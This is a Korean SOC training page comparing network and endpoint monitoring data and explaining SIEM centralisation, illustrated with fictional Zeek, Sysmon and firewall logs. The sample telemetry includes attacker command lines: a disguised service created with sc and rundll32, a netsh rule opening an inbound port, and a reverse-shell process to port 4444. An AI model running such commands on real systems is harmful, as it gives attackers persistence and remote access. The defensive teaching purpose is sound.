---
title: "네트워크 데이터 대 엔드포인트 데이터, 그리고 한곳에 모으기 — 둘 다 필요한가, 각각이 실패할 때, 데이터 소스 개관, 데이터가 SIEM에 닿는 방법"
tags:
  - training
  - blue-team
  - soc
  - soc-operations
  - nsm
  - logging
  - siem
---

# 네트워크 데이터 대 엔드포인트 데이터, 그리고 한곳에 모으기 — 둘 다 필요한가, 각각이 실패할 때, 데이터 소스 개관, 데이터가 SIEM에 닿는 방법 { #data-sources-centralisation }

!!! abstract "이 페이지에서 다루는 것"
    앞 페이지에서 모니터링의 두 면을 소개했습니다. 이 페이지는 모든 SOC가 언젠가 다투게 되는 질문들을 다룹니다. 첫째, <strong>"Y가 있으면 고품질 X는 필요 없나?"</strong> — 엔드포인트 로그가 훌륭하면 네트워크 데이터가 여전히 필요한가, 그 반대는? 짧은 답, 어려운 답, 그리고 어떻게 정하고 정당화할지. 둘째, <strong>한쪽이 실패하는 두 시나리오</strong>. 네트워크 데이터만으로는 느려지는 위장 악성코드 다운로드(Zeek `files.log` 한 줄, 이어서 이벤트 4688/Sysmon 1, Sysmon 11, 7045, 4697, 4946이 담긴 엔드포인트 프로세스 트리를 한 줄씩 읽기), 그리고 공격자가 꺼 버린 EDR — 네트워크만 계속 지켜보는 경우(이벤트 7036, 7045, Sysmon 6, Defender 5001, Sysmon 4, Zeek 비컨 설명). 셋째, <strong>엔드포인트 데이터가 더 자세한 이유</strong>와 양쪽이 각각 잘하는 것을 정리한 표. 넷째, <strong>모니터링 데이터 소스 개관</strong> — 흔한 네트워크·엔드포인트 소스 전부와 각각이 더해 주는 것, 그리고 방화벽과 엔드포인트가 각각 본 4444 포트 예제. 다섯째, <strong>중앙 집중</strong>. 중앙 검색 없는 조사가 어떤 모습인지(콘솔 열두 개 돌아다니기), 대신 원하는 것(모든 것을 한 번에 검색), 그리고 <strong>데이터가 SIEM에 닿는 방법</strong> — Zeek가 트래픽을 로그로, 수집기가 흐름을 로그로 바꾸고, 에이전트가 호스트 로그를 보내고, 커넥터가 클라우드 로그를 가져오는 것, 그리고 필드 정규화가 왜 한 번의 검색을 가능하게 하는지. 마지막에 섹션 정리가 있습니다. 2026년 관점에서는 EDR 킬러, SIEM 시장 통합, Microsoft Sentinel의 Defender 포털 이동과 데이터 레이크, 보안 데이터 파이프라인과 OCSF, SIEM 속 AI를 다룹니다.

!!! note "표기"
    **[보충]** = 꼭 알아야 할 실무 보충, **[정정]** = 흔히 잘못 알려진 내용 정정, **[변경됨]**/**[주의]** = 최근 바뀐 점과 옛 방식대로 하면 위험한 점. 회사 이름, 호스트 이름, 사용자 이름, 도메인(모두 `.example`), IP(문서용·사설 대역), 파일 이름, 해시, 시각, 비용은 설명용 가상 값입니다. 공개 도구, 제품, 회사 이름은 그것이 무엇인지 설명하려고 쓴 것입니다. 실제로 쓰기 전에 최신 내용을 확인하세요.

## 한눈에 보는 핵심 8가지 { #key-points }

1. "엔드포인트 로그가 훌륭하면 네트워크 데이터가 필요한가?" — 빠른 답은 <strong>네, 가능하면 둘 다</strong>입니다. 공격자를 잡는 서로 독립된 방법이 많을수록 늘 낫습니다. 진짜 질문은 여러분의 위협, 네트워크, 팀 실력, 예산에 비춰 <strong>한쪽만으로 충분한가</strong>입니다.
2. <strong>네트워크 데이터만 있으면 악성코드 질문에 느립니다.</strong> 파일을 내려받았다는 건 보이지만, 그게 무슨 일을 했는지 알려면 꺼내서 따로 분석해야 하고, 샌드박스는 속을 수 있습니다.
3. <strong>엔드포인트 데이터가 더 자세한 소스</strong>입니다. 프로세스, 부모, 명령줄, 사용자, 건드린 파일과 레지스트리 키, 만든 서비스, 만든 네트워크 연결까지 보여 줍니다. 감염 범위를 정하고 직접 정리하기까지 할 만큼인 경우가 많습니다.
4. <strong>엔드포인트는 믿을 수 없는 목격자입니다.</strong> 권한을 충분히 얻은 공격자는 자기가 장악한 호스트의 EDR과 로깅을 끄거나 눈멀게 할 수 있습니다. 탭에서 나오는 네트워크 데이터는 그들이 끄기 훨씬 어려워서 예비 목격자가 됩니다.
5. <strong>감시자를 감시하세요.</strong> 호스트의 보안 에이전트나 로그 흐름이 조용해질 때, 보안 서비스가 멈출 때, 드라이버가 로드될 때, 보호 기능이 꺼질 때 경보를 내세요.
6. 소스마다 <strong>같은 이벤트를 다른 자세함으로</strong> 담을 수 있습니다. 방화벽은 4444 포트로 가는 연결을 보고, 엔드포인트는 어느 프로세스가 어떤 명령줄로 그걸 만들었는지 보여 줍니다.
7. <strong>중앙 검색</strong>이 없으면 조사는 도구마다 하나씩 로그인하는 일이 됩니다. 느리고, 실수하기 쉽고, 있는 줄도 잊은 소스를 놓칩니다. <strong>SIEM</strong>은 네트워크, 엔드포인트, 클라우드 데이터를 한곳에서 검색하고 경보할 수 있게 해 줍니다.
8. SIEM은 대개 <strong>텍스트 로그</strong>를 받습니다. 네트워크 트래픽과 흐름은 먼저 <strong>로그로 바꿔야</strong> 하고(트래픽은 Zeek, NetFlow는 흐름 수집기), 호스트 로그는 <strong>에이전트</strong>가, 클라우드 로그는 <strong>커넥터</strong>가 보냅니다. 쓸모 있는 데이터를 최대한 한곳에, 일관된 필드 이름으로 모으는 것이 탐지와 조사를 돌아가게 합니다.

## SOC에서 왜 중요한가 { #why }

예산은 한정돼 있고, SOC는 관리자, 벤더, 감사인에게서 이런 질문을 받게 됩니다. EDR이 이미 있는데 네트워크 센서가 "정말" 필요한가, 좋은 방화벽이 있는데 EDR이 필요한가. 분석가는 데이터 종류마다 강점과 사각지대를 이해해야 정직하게 논리를 세울 수 있고, 더 실무적으로는 어떤 소스가 빠졌거나 조용할 때 어디를 봐야 할지 알 수 있습니다.

중앙 집중은 일상 업무에서 더 중요합니다. 분석가 하루의 대부분은 <strong>데이터를 읽고 해석하는 데</strong> 씁니다. 다른 콘솔에 로그인하고, IP 주소를 다시 치고, 도구 사이에서 시간대를 바꾸는 데 쓰는 1분은 분석하지 못한 1분입니다. 그리고 한곳에서 검색할 수 없는 소스는 바쁜 조사 중에 잊히기 쉽습니다.

## "Y가 있으면 고품질 X는 필요 없나?" { #x-if-y }

두 질문이 계속 나옵니다.

1. "<strong>엔드포인트</strong> 로그가 정말 좋으면 <strong>네트워크</strong> 데이터가 필요한가요?"
2. "<strong>네트워크</strong> 데이터는 정말 좋은데 엔드포인트 가시성이 약해요. 괜찮은가요?"

<strong>짧은 답</strong>은, 악성 활동을 잡는 <em>서로 독립된</em> 방법이 많을수록 늘 낫다는 것, 그러니 가능하면 둘 다 원한다는 것입니다. 금고 안에 카메라도 있고 문 앞에 경비원도 있는 은행을 떠올려 보세요. 카메라를 가린 도둑도 경비원 앞을 지나가야 하고, 경비원을 속인 도둑도 카메라에 찍힙니다.

<strong>어려운 질문</strong>은 한쪽만으로 <em>충분한가</em>입니다. "충분하다"는 보통 "신경 쓰는 공격을 거의 다, 거의 비슷하게 잘 잡는다" 정도의 뜻입니다. 한 데이터 종류만으로도 거기에 가까이 갈 수는 있지만, 아래 시나리오들은 각각이 어디서 모자라는지 보여 줍니다. 그 빈틈이 둘 다 제대로 운영하는 데 드는 상당한 비용과 복잡함을 정당화하느냐는 다음을 바탕으로 한 사업상 결정입니다.

| 요인 | 네트워크 데이터를 늘리는 쪽 | 엔드포인트 데이터를 늘리는 쪽 |
| --- | --- | --- |
| <strong>예상 위협</strong> | 엔드포인트 도구를 끄는 실력 있는 공격자, 에이전트를 깔 수 없는 비관리·IoT 장비 | 빠른 범위 파악과 정리가 가장 중요한 범용 악성코드와 랜섬웨어 |
| <strong>네트워크 모양</strong> | 중앙 데이터센터, OT/산업 네트워크, 많은 동서 트래픽 | 원격 근무 중심, 클라우드 우선, 센서를 지나는 트래픽이 적음 |
| <strong>팀 전문성</strong> | Zeek, PCAP, 프로토콜에 익숙한 분석가 | 프로세스 트리와 호스트 아티팩트에 익숙한 분석가 |
| <strong>예산</strong> | 센서와 패킷 저장 공간 | 장비당 EDR 라이선스 |

### 실제 예제: 선택을 정당화하기 { #justify }

Corvel Logistics는 노트북과 서버의 95%에 EDR이 있고, 네트워크 센서는 인터넷 경계에만 있습니다. SOC 리드가 데이터센터 코어에 센서를 더하고 싶어 합니다. 재무 이사가 "EDR이 다 덮잖아요"라며 이유를 묻습니다. SOC 리드의 한 장짜리 논리입니다.

```text
1. What EDR cannot see (asset list vs EDR console, this month):
   - 310 devices with no agent possible: printers, badge readers, depot scanners,
     building controllers, 14 appliances (VPN, storage, hypervisor hosts)
   - 5% of Windows hosts missing or broken agents at any given time
2. Our threat profile (top 3): ransomware affiliates, credential theft, supplier compromise.
   Ransomware affiliates routinely disable EDR before encrypting (industry reporting, 2025-26).
3. What the sensors add: an independent record of all east-west traffic in the data centre
   that an attacker on a host cannot switch off; lateral movement (SMB, RDP, WinRM)
   between hosts even when their agents are dead.
4. Cost: 2 sensors + 30 days of metadata storage + 3 days of packets.
5. Risk if we don't: an intrusion that kills EDR on servers would be visible only at the edge,
   and only when it reaches the internet.
```

논리가 어떻게 짜였는지 보세요. 1번은 <strong>빈틈</strong>(한쪽이 못 보는 것: 에이전트를 깔 수 없는 장비 310대, 늘 5%쯤 빠지거나 고장 난 에이전트), 2번은 그 빈틈을 이용할 <strong>위협</strong>(랜섬웨어 계열사는 암호화 전에 EDR을 끄는 게 일상), 3번은 <strong>다른 쪽이 더해 주는 것</strong>(호스트의 공격자가 끌 수 없는 동서 트래픽 기록, 에이전트가 죽어도 보이는 측면 이동), 4번은 <strong>비용</strong>, 5번은 <strong>아무것도 안 할 때의 위험</strong>. SOC 기초 섹션에서 본 위험 성향의 언어 그대로입니다.

## 네트워크 데이터나 엔드포인트 데이터만으로 모자랄 때 { #not-enough }

### 시나리오 1 — 악성코드 파일(네트워크 데이터만으로는 느림) { #scenario-1 }

위협 헌팅 중에 분석가가 노트북 `WS-DPT-117`(`10.10.9.40`)이 모르는 도메인 `cdn-updates.tallow-media.example`과 엮인 새 IP `198.51.100.52`에 연결하는 걸 봅니다. 둘 다 어떤 위협 인텔리전스 목록에도 없지만, 사용자는 그 직후 컴퓨터가 "이상하다"고 말합니다. Corvel의 프록시는 이 분류에 대해 TLS를 복호화하므로, 프록시 뒤의 Zeek가 다운로드를 기록했습니다.

```json
{"ts":1796299331.40,"uid":"Cq8Z3nT1aa","id.orig_h":"10.10.9.40","id.resp_h":"198.51.100.52",
 "method":"GET","host":"cdn-updates.tallow-media.example","uri":"/v2/calc.exe",
 "status_code":200,"resp_mime_types":["application/x-dosexec"],"response_body_len":184320}
```

```json
{"ts":1796299331.62,"fuid":"FkR21p3Yzs","uid":"Cq8Z3nT1aa","source":"HTTP",
 "mime_type":"application/x-dosexec","filename":"calc.exe","total_bytes":184320,
 "sha256":"9b0c...e41f","extracted":"extract-1796299331-HTTP-FkR21p3Yzs.exe"}
```

첫 줄은 `http.log`입니다. 그 호스트에 `/v2/calc.exe`를 `GET`으로 요청했고, 상태 `200`(성공), Zeek가 응답 본문을 내용으로 보고 Windows 실행 파일(`application/x-dosexec`)이라고 알아봤고, 크기는 184,320바이트. 둘째 줄은 `files.log`입니다. 같은 전송(`uid`로 이어짐), 파일 ID(`fuid`), 파일 이름, SHA-256 해시, 그리고 — 이 센서는 실행 파일을 추출하도록 설정돼 있어서 — 저장된 사본의 경로.

그러니 네트워크가 말해 주는 건: <strong>`calc.exe`라는 순진한 이름의 Windows 프로그램을 새 도메인에서 내려받았다</strong>. 네트워크 데이터만 있다면 다음 수는?

1. 해시를 조회한다 — 결과 없음(새것이거나 맞춤형 악성코드).
2. 추출된 파일을 격리된 분석 장비로 옮겨 <strong>샌드박스</strong>에 넣고 보고서를 기다린다(보통 5–15분, 수동 리버스 엔지니어링이면 더 오래).
3. 샘플이 샌드박스를 알아채고 조용히 끝나 버리지 않기를 바란다 — 가상 머신, 분석 도구, 사용자 활동 부재를 확인하고 아무것도 안 하는 악성코드도 있습니다.
4. 좋은 보고서를 받아도, 그 파일이 무엇을 *할 수 있는지*만 알 뿐 `WS-DPT-117`에서 무엇을 *했는지*는 여전히 모릅니다.

그사이 공격자는 마음대로 움직입니다. <strong>엔드포인트 데이터</strong>가 있으면 같은 질문 — "실행됐을 때 무슨 일이 있었나?" — 에 그 장비의 프로세스 생성 로그를 꺼내는 것만으로 답합니다.

### 엔드포인트 데이터가 더 자세하다 { #endpoint-detail }

Corvel의 EDR(과 Sysmon)이 `WS-DPT-117`에서 기록한 것입니다. 핵심 이벤트를 프로세스 트리로 보면 이렇습니다.

```text
explorer.exe (PID 4120, user CORVEL\a.huang)
 └─ calc.exe  (PID 8812)  C:\Users\a.huang\Downloads\calc.exe          [4688 / Sysmon 1]
      ├─ file create   C:\Windows\System32\qxv7rk2.dll                   [Sysmon 11]
      ├─ cmd.exe /c sc create WlanSvcHelper binPath= "C:\Windows\System32\rundll32.exe
      │        C:\Windows\System32\qxv7rk2.dll,Start" start= auto
      │        DisplayName= "WLAN AutoConfig Helper"                     [4688 / Sysmon 1]
      │     └─ service installed: WlanSvcHelper (LocalSystem, auto start) [System 7045 / Security 4697]
      ├─ netsh.exe advfirewall firewall add rule name="WLAN Discovery" dir=in
      │        action=allow protocol=TCP localport=50443                [4688 / Sysmon 1]
      │     └─ firewall rule added: "WLAN Discovery"                     [Security 4946]
      └─ network connect 198.51.100.52:443                               [Sysmon 3]
```

위에서부터 읽어 봅니다.

- <strong>`Downloads`에서 시작된 `calc.exe`</strong>, 부모는 사용자 자신의 `explorer.exe`(더블클릭). 진짜 계산기는 `C:\Windows\System32\`에 있습니다. `Downloads`에 같은 이름의 사본이 있다는 것부터 수상합니다. ATT&CK <strong>T1204.002</strong>(User Execution: Malicious File). 여기 이벤트는 <strong>4688</strong>(Security 로그, "A new process has been created") 또는 <strong>Sysmon 1</strong>입니다. 둘 다 프로세스가 시작될 때마다 생기고, 공격자가 하는 거의 모든 일은 프로세스로 돌아야 하니 공격자에게 중요합니다.
- <strong>무작위 이름의 DLL을 `System32`에 썼습니다</strong>(<strong>Sysmon 11</strong>, "File created", 파일이 만들어지거나 덮어써질 때 생김). 평범한 사용자 애플리케이션은 Windows 시스템 폴더에 쓰지 않고, 쓰려면 관리자 권한이 필요합니다 — 그러니 이 프로세스는 권한 상승 상태로 돌고 있었습니다. 공격자가 `System32`를 좋아하는 건 거기 있는 파일이 공식처럼 보이기 때문입니다.
- <strong>Wi-Fi 구성 요소로 위장한 서비스를 만들었습니다.</strong> 이름 `WlanSvcHelper`, 표시 이름 "WLAN AutoConfig Helper", `rundll32.exe`로 그 DLL을 실행, <strong>LocalSystem</strong>(가장 강력한 로컬 계정)으로 자동 시작. Windows는 이것을 System 로그에 <strong>7045</strong>("A service was installed in the system")로, 감사 정책이 켜져 있으면 Security 로그에 <strong>4697</strong>로 기록합니다. 서비스는 <strong>지속성</strong>(재부팅해도 살아남음)과 <strong>SYSTEM 권한</strong>을 주므로 공격자에게 중요합니다. ATT&CK <strong>T1543.003</strong>(Create or Modify System Process: Windows Service), 가짜 Wi-Fi 이름은 <strong>T1036.004</strong>(Masquerading: Masquerade Task or Service).
- <strong>`netsh`로 TCP 50443을 허용하는 인바운드 방화벽 규칙을 추가했습니다.</strong> Windows는 <strong>4946</strong>("A change has been made to Windows Firewall exception list. A rule was added")을 기록합니다. 공격자는 다시 접속해 들어오거나 다른 감염 장비가 이 장비에 닿도록 포트를 엽니다. ATT&CK <strong>T1562.004</strong>(Impair Defenses: Disable or Modify System Firewall).
- <strong>`198.51.100.52`에 연결했습니다</strong>(<strong>Sysmon 3</strong>) — 네트워크가 보여 준 바로 그 IP. 이제 네트워크 연결이 그걸 만든 프로세스에 묶였습니다.

분석가가 답해야 할 세 가지 질문에 답해 봅니다.

| 질문 | 엔드포인트 데이터로 본 답 |
| --- | --- |
| <strong>나쁜 건가?</strong> | 네. Downloads의 위장 바이너리, System32에 쓰기, 가짜 서비스, 방화벽 구멍. 정상 설치 프로그램은 이렇게 행동하지 않습니다. |
| <strong>어떤 권한으로 돌았나?</strong> | 권한 상승 상태(System32에 쓰고 서비스를 만들었음). 그 서비스는 이제부터 SYSTEM으로 돕니다. |
| <strong>어떻게 정리하나?</strong> | 트리의 항목을 하나씩 되돌립니다. `WlanSvcHelper` 서비스를 멈추고 지우고, `qxv7rk2.dll`과 `calc.exe`를 지우고, "WLAN Discovery" 방화벽 규칙을 없애고, 도메인/IP를 차단합니다. 그다음 일반 사용자가 어떻게 권한 상승을 얻었는지, 다른 호스트에 같은 해시나 서비스 이름이 있는지 묻습니다. (심각한 침해라면 수동 정리보다 장비를 다시 구축하는 편이 대개 안전합니다.) |

엔드포인트 데이터가 없으면 이런 세부를 알기 위해 샌드박스나 공개 보고서에 기대야 합니다. 그런데 실력 있는 공격자의 맞춤형 악성코드라면 보고서가 없을 수 있고, 샌드박스는 아무것도 보여 주지 않을 수 있습니다.

### 시나리오 2 — 실패한 EDR(엔드포인트 데이터만으로는 꺼질 수 있음) { #scenario-2 }

두 번째 시나리오는 벤더가 대충 넘기거나 일어나기 어렵다고 말할 수도 있지만, 실제로 자주 일어나고 피해가 큽니다.

1. Corvel이 새 EDR 제품군을 배포합니다.
2. 공격자가 EDR이 처음엔 못 잡는 방법으로 직원을 피싱합니다.
3. 얻은 접근(과 약간의 권한 상승)으로 그 장비의 <strong>로깅과 EDR을 끕니다</strong>.
4. 공격은 그 장비에서 계속되고, 어떤 엔드포인트 도구도 보지 못합니다.

보안 벤더와 운영체제는 이걸 막으려고 애씁니다 — 변조 방지, 보호된 프로세스, 알려진 취약 드라이버 차단 — 하지만 여전히 흔합니다. 자주 쓰이는 방법이 <strong>취약 드라이버 가져오기(Bring Your Own Vulnerable Driver, BYOVD)</strong>입니다. 공격자가 정상이지만 취약한 서명된 드라이버를 설치하고, 그 결함으로 커널에서 코드를 실행하고, 거기서 보안 프로세스를 종료합니다. ATT&CK <strong>T1562.001</strong>(Impair Defenses: Disable or Modify Tools), 드라이버 단계는 흔히 <strong>T1068</strong>(Exploitation for Privilege Escalation).

핵심 논리: <strong>엔드포인트는 믿을 수 없는 목격자입니다.</strong> 침해된 기계에게 자기 침해를 정직하게 보고해 달라고 부탁하는 셈입니다. 대부분은 그렇게 하겠지만, 실력 있는 공격자 앞에서는 아닐 수 있습니다. 해결책은 <strong>믿을 수 있고 독립된 네트워크 데이터 공급</strong>, 가능하면 탭에서 오는 것 — 호스트의 공격자가 그냥 "꺼 버릴" 수 없는 것입니다.

엔드포인트가 눈멀었다는 걸 어떻게 알까요? 로깅이 죽기 전에 도착한다면 이런 신호들이 있습니다.

| 신호 | 위치 | 뜻과 중요한 이유 |
| --- | --- | --- |
| 서비스 유형이 `kernel mode driver`이고 경로가 이상한 <strong>7045</strong> | System 로그 | 드라이버가 서비스로 설치됨. 취약 드라이버는 보통 이렇게 로드됨. |
| <strong>Sysmon 6</strong>, "Driver loaded" | Sysmon 로그 | 드라이버 로드마다 해시와 서명을 기록. 알려진 취약 드라이버 목록과 비교. |
| <strong>7036</strong>, "The *X* service entered the stopped state" | System 로그 | 서비스가 멈춤. *X*가 EDR, 백신, Sysmon 서비스라면 위험 신호. |
| <strong>Sysmon 4</strong>, "Sysmon service state changed" | Sysmon 로그 | Sysmon 자체가 멈추거나 시작됨. |
| <strong>Defender 5001</strong>, "Real-time protection is disabled" | `Microsoft-Windows-Windows Defender/Operational` | 백신 보호가 꺼짐. |
| <strong>1102</strong> / <strong>104</strong>, 로그 삭제 | Security / System 로그 | 흔적 지우기(T1070.001). |
| <strong>하트비트 공백</strong> | SIEM / EDR 콘솔 | 호스트가 네트워크에는 있는데 이벤트를 보내지 않음. |

마지막 줄이 가장 튼튼합니다. 공격자가 흔적을 남기느냐에 기대지 않기 때문입니다. 엔드포인트의 침묵을 네트워크가 여전히 보는 것과 합쳐 보세요.

```text
EDR console:   WS-FIN-022  last check-in 2026-12-03 13:02 UTC   status: OFFLINE
SIEM (Windows logs from WS-FIN-022): last event 13:01:58 UTC

Zeek conn.log, 13:00-15:00 UTC, id.orig_h = 10.10.12.22 (WS-FIN-022):
  every ~60 s   -> 203.0.113.140:443   orig_bytes ~ 900   resp_bytes ~ 4,200   (118 connections)
  14:41:07      -> 10.20.1.15:445      SMB  orig_bytes 2,104,330            (file server)
  14:52:30      -> 203.0.113.140:443   orig_bytes 412,883,102               (large upload)
```

EDR은 노트북이 "오프라인"이라고 하지만, Zeek는 아주 살아 있다고 말합니다. 외부 IP로 1분마다 비컨(명령·제어, T1071.001), 파일 서버에서 복사, 그리고 400 MB가 넘는 업로드(유출, T1041). 네트워크 센서가 없었다면 이 호스트는 그냥 시야에서 사라졌을 겁니다.

**[보충]** 탐지로 만들어 두세요. "지난 30분 동안 네트워크 데이터(DHCP, Zeek, 방화벽)에서 보인 호스트 **그리고** 같은 기간 EDR이나 로그 에이전트에서 이벤트가 없음". 고장 난 에이전트와 공격자 둘 다 잡습니다. 둘 다 알아야 할 일입니다.

### 한눈에 보는 강점 { #strengths }

| | 네트워크 데이터 | 엔드포인트 데이터 |
| --- | --- | --- |
| <strong>자세함</strong> | 누가, 언제, 얼마나, 프로토콜, 가끔 내용 | 프로세스, 부모, 명령줄, 사용자, 파일, 레지스트리, 서비스 |
| <strong>트래픽의 주인 찾기</strong> | IP와 포트만(사용자는 프록시/DHCP로) | 각 연결을 만든 정확한 프로그램 |
| <strong>암호화 트래픽</strong> | 복호화하지 않으면 메타데이터만 | 암호화 전/복호화 후의 데이터를 봄 |
| <strong>변조 저항</strong> | 탭이면 높음 — 침해된 호스트가 끌 수 없음 | 낮음 — 권한 있는 공격자가 끄거나 눈멀게 할 수 있음 |
| <strong>비관리 장비 범위</strong> | 됨(프린터, IoT, 어플라이언스, 손님) | 안 됨 — 에이전트가 필요 |
| <strong>원격/클라우드 범위</strong> | 트래픽이 센서나 흐름 로그를 지나는 곳만 | 에이전트가 도는 곳이면 어디든 |
| <strong>범위 파악과 정리</strong> | 어떤 호스트가 나쁜 IP와 통신했나 | 각 호스트에서 정확히 무엇이 바뀌었나 |

일반적으로 <strong>하나만 골라야 한다면 엔드포인트 데이터가 더 나은 선택</strong>입니다. 그냥 더 자세하고, 호스트 자신의 네트워크 활동도 담고 있습니다. 하지만 "더 낫다"가 "충분하다"는 아닙니다. 두 시나리오가 성숙한 SOC가 둘 다 유지하는 이유를 보여 줍니다.

## 모니터링 데이터 소스 개관 { #sources-overview }

데이터 소스를 머릿속에서 나눌 때는 <strong>말 그대로 텍스트 로그인지가 아니라 무엇을 설명하는지</strong>로 나누면 좋습니다. 회선 위의 트래픽인가, 엔드포인트 위의 활동인가.

| 네트워크(NSM) 데이터 | 더해 주는 것 |
| --- | --- |
| <strong>네트워크 추출</strong>(예: Zeek) | 트래픽의 프로토콜 수준 로그: 연결, DNS, HTTP, TLS, SMB, 파일 |
| <strong>라우터와 스위치</strong>(NetFlow/IPFIX) | 누가 누구와 얼마나 통신했는지에 대한 싸고 오래가는 기록 |
| <strong>네트워크 방화벽</strong> | 허용/차단 결정. 차세대 방화벽은 7계층 애플리케이션 정보를 더함 |
| <strong>IDS / IPS / NDR</strong> | 걸린 규칙이 담긴 경보, 가끔은 그 원인이 된 패킷. NDR은 행동 분석을 더함 |
| <strong>프록시</strong> | 사용자, URL, 메서드, 분류 — 웹 트래픽의 7계층 세부 |
| <strong>웹 애플리케이션 방화벽</strong> | 우리 웹 애플리케이션을 노린 공격 |
| <strong>서비스 로그</strong> | DHCP, DNS, HTTP(S) 서버, SMTP, SMB, FTP, SSH, Kerberos — 그 서비스를 제공하는 서버에서 |

| 엔드포인트·애플리케이션 데이터 | 더해 주는 것 |
| --- | --- |
| <strong>인증 로그</strong> | 로그온 성공과 실패, 어떻게, 어디서 |
| <strong>백신, HIDS/HIPS, EDR</strong> | 악성으로 판정된 파일, 수상한 프로세스, 파일 변경, 전체 텔레메트리 |
| <strong>프로세스 명령줄</strong> | 각 프로세스가 어떻게, 무엇에 의해 시작됐나 |
| <strong>실행 파일</strong> | 어떤 소프트웨어가 있고 도는지(목록, 해시, 애플리케이션 제어 로그) |
| <strong>취약점 스캐너</strong> | 호스트마다 어떤 약점이 있나 |
| <strong>DLP</strong> | 사용자가 파일을 어떻게 옮기고 민감 데이터를 어떻게 다루나 |
| <strong>애플리케이션 접근 로그</strong> | 애플리케이션에 들어온 요청, 예: 웹 서버의 접근 로그 |
| <strong>애플리케이션 감사 로그</strong> | 로그인한 사용자가 애플리케이션 안에서 한 일, 예: 인사 시스템 |

### 실제 예제: 같은 이벤트, 두 가지 자세함 { #port-4444 }

네트워크 방화벽이 이렇게 기록합니다.

```text
Dec  3 15:22:09 fw-dc-01 action=deny rule=Default-Deny src=10.20.3.18 sport=61022 dst=203.0.113.9 dport=4444 proto=tcp
```

데이터센터의 서버(`10.20.3.18`)가 TCP <strong>4444</strong>로 나가려다 차단됐습니다. 4444는 Metasploit Meterpreter 리버스 셸의 기본 포트라서 수상합니다(ATT&CK <strong>T1571</strong>, Non-Standard Port). 하지만 방화벽은 서버의 *무엇이* 시도했는지 아무것도 알려 줄 수 없습니다.

엔드포인트가 빈틈을 채웁니다(Sysmon 3이 `ProcessGuid`로 Sysmon 1과 이어짐).

```text
Sysmon 1:  Image: C:\Windows\Temp\upd.exe
           CommandLine: upd.exe -h 203.0.113.9 -p 4444
           ParentImage: C:\Program Files\Apache Group\Tomcat\bin\tomcat9.exe
           User: NT AUTHORITY\NETWORK SERVICE
Sysmon 3:  Image: C:\Windows\Temp\upd.exe  DestinationIp: 203.0.113.9  DestinationPort: 4444
```

이제 악성 프로세스(`Temp`의 `upd.exe`), 그 명령줄(`-h`로 호스트 203.0.113.9, `-p`로 포트 4444), 그리고 — 결정적으로 — <strong>부모가 Tomcat 웹 서버</strong>라는 걸 압니다. 누군가 웹 애플리케이션을 공격(T1190)했고, 그 애플리케이션이 페이로드를 실행한 것입니다. `User`가 웹 서버 서비스 계정 `NETWORK SERVICE`인 것도 이 해석과 맞습니다. 프로세스를 죽이고, 서버를 봉쇄하고, 웹 애플리케이션을 바로 들여다볼 수 있습니다. 이번엔 방화벽 차단이 리버스 셸을 막아 줬고, 엔드포인트 데이터는 이게 얼마나 심각한지 알려 줬습니다.

## 중앙 검색이 없으면 { #without-central }

거의 모든 보안 도구는 자체 검색 화면이 있습니다. 각 도구의 특별한 기능을 쓸 때는 유용하지만, 한곳에서 검색할 수 없다면 어떻게 조사할지 생각해 보세요. 경보가 IP `203.0.113.66`이 악성일 수 있다고 말합니다. 어떤 도구가 그 IP에 대해 뭔가 알까요? 들여다보기 전엔 모릅니다.

| # | 콘솔 | 로그인, 검색, 읽기 | 찾은 것 |
| --- | --- | --- | --- |
| 1 | 네트워크 IPS | 6분 | 경보 2건 |
| 2 | 방화벽 관리자 | 8분(시간대가 다름) | 호스트 3대에서 허용된 연결 41건 |
| 3 | 프록시 | 7분 | 사용자 3명, 다운로드 1건 |
| 4 | DNS 서버 로그(DC마다 원격 데스크톱으로) | 15분 | 그 IP로 풀리는 도메인 2개 |
| 5 | NetFlow 분석기 | 6분 | 첫 접촉 9일 전 |
| 6 | PCAP 시스템 | 10분 | 최근 3일치 패킷만 |
| 7 | EDR | 8분 | 수상한 프로세스가 있는 호스트 1대 |
| 8 | 백신 콘솔 | 5분 | 없음 |
| 9 | 인증 로그 | 12분 | ?(확인을 잊음) |
| 10 | 클라우드 감사 로그 | — | (있는 줄 몰랐음) |
| 11 | 위협 인텔리전스 플랫폼 | 4분 | 오래된 보고서 1건 |
| 12 | DLP, UEBA, 애플리케이션 제어 | — | 확인 안 함 |

약 <strong>1시간 반</strong>의 클릭, 언제 터질지 모르는 시간대 실수, 그리고 끝내 확인하지 못한 소스 둘. 이것이 "회전의자" 조사이고, 사고를 놓치는 방식입니다.

## 원하는 것: 검색하고 경보할 한 곳 { #what-we-want }

목표는 <strong>중앙 집중</strong>입니다. 네트워크(NSM), 엔드포인트(CSM), 클라우드 데이터를 모두 SIEM에서 검색할 수 있게. 그러면 같은 조사가 모든 데이터 소스에 걸친 IP <strong>검색 한 번</strong>으로 시작됩니다.

```text
source.ip : "203.0.113.66" or destination.ip : "203.0.113.66"
```

이것은 Kibana Query Language(이 파트의 SIEM 섹션에서 깊이 다룹니다) 질의입니다. 토큰별로: `source.ip`는 필드 이름, `:`는 "이 값을 가진다", `"203.0.113.66"`은 값, `or`는 두 조건을 합침, `destination.ip : "203.0.113.66"`은 그 IP가 목적지인 이벤트에 맞음. 모든 데이터 소스를 같은 필드 이름에 맞춰 두었기 때문에(아래 정규화 참고), 이 한 줄이 방화벽, 프록시, Zeek, EDR, 클라우드 로그를 한 번에 검색합니다.

데이터 소스별로 묶은 결과는 이런 모습입니다.

| 데이터 소스 | 건수 | 처음 본 시각(UTC) | 마지막 본 시각(UTC) | 호스트 / 사용자 |
| --- | --- | --- | --- | --- |
| `zeek.conn` | 118 | 2026-11-24 08:02 | 2026-12-03 14:10 | `10.10.4.23`, `10.10.6.71`, `10.10.9.40` |
| `zeek.dns` | 26 | 2026-11-24 08:02 | 2026-12-03 14:10 | `api.lumen-tile.example`, `cdn.lumen-tile.example`로 풀림 |
| `firewall` | 41 | 2026-11-24 08:02 | 2026-12-03 14:10 | 호스트 3대, 모두 허용 |
| `proxy` | 33 | 2026-11-24 08:03 | 2026-12-03 14:09 | 사용자 `t.okafor`, `r.vance`, `a.huang`, 다운로드 1건 |
| `netflow` | 121 | 2026-11-24 08:02 | 2026-12-03 14:10 | 같은 호스트 3대 |
| `edr.alerts` | 1 | 2026-12-03 13:58 | — | `WS-DPT-117`: `winword.exe`의 수상한 자식 프로세스 |
| `ids` | 2 | 2026-12-03 09:14 | 2026-12-03 13:58 | 규칙 "possible beacon, fixed interval" |
